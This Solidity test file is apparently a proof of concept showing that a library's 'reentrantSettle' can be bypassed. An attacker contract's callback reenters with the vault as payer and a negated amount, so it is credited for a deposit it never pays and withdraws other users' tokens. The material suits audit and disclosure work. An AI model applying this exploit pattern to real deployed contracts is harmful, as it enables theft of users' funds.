// SPDX-License-Identifier: GPL-2.0-or-later
pragma solidity ^0.8.17;

import { PRBTest } from "@prb/test/PRBTest.sol";
import { RFTLib, RFTPayer } from "src/Util/RFT.sol";
import { MintableERC20 } from "src/ERC/ERC20.u.sol";
import { Auto165 } from "src/ERC/Auto165.sol";

/// Vault that credits depositors for tokens it requests through reentrantSettle.
/// `settleWith` is a generic public settlement entrypoint (like RFTTestHelper.reentrantSettle).
contract VictimVault {
    MintableERC20 public token;
    mapping(address => uint256) public credit;

    constructor(MintableERC20 _token) {
        token = _token;
    }

    function _settle(address payer, int256 amount) internal {
        address[] memory tokens = new address[](1);
        tokens[0] = address(token);
        int256[] memory amounts = new int256[](1);
        amounts[0] = amount;
        RFTLib.reentrantSettle(payer, tokens, amounts, "");
    }

    function settleWith(address payer, int256 amount) external {
        _settle(payer, amount);
    }

    function deposit(address payer, uint256 amount) external {
        _settle(payer, int256(amount));
        credit[msg.sender] += amount; // credited after RFT "verified" receipt
    }

    function withdraw(uint256 amount) external {
        credit[msg.sender] -= amount;
        token.transfer(msg.sender, amount);
    }
}

contract SelfTransferPayer is RFTPayer, Auto165 {
    VictimVault public vault;

    function setVault(VictimVault v) external {
        vault = v;
    }

    function tokenRequestCB(address[] calldata, int256[] calldata requests, bytes calldata) external returns (bytes memory) {
        // Pay nothing. Reenter with payer = vault and negative amount -> self-transfer cancels delta.
        vault.settleWith(address(vault), -requests[0]);
        return "";
    }
}

contract RFTSelfTransferPoC is PRBTest {
    function testSelfTransferBypassesPayment() public {
        MintableERC20 token = new MintableERC20("eth", "ETH");
        VictimVault vault = new VictimVault(token);
        SelfTransferPayer attacker = new SelfTransferPayer();
        attacker.setVault(vault);

        // Honest users' funds already in the vault.
        token.mint(address(vault), 100 ether);
        uint256 vaultBefore = token.balanceOf(address(vault));

        // Attacker "deposits" 10 ether via the malicious payer, pays nothing.
        vm_deposit(vault, attacker, 10 ether);

        assertEq(token.balanceOf(address(vault)), vaultBefore, "vault received nothing");
        assertEq(vault.credit(address(this)), 10 ether, "but attacker was credited");

        // Attacker cashes out the unpaid credit with honest users' funds.
        vault.withdraw(10 ether);
        assertEq(token.balanceOf(address(this)), 10 ether, "attacker stole 10 ether");
        assertEq(token.balanceOf(address(vault)), 90 ether, "vault lost 10 ether");
    }

    function vm_deposit(VictimVault vault, SelfTransferPayer attacker, uint256 amt) internal {
        vault.deposit(address(attacker), amt);
    }
}
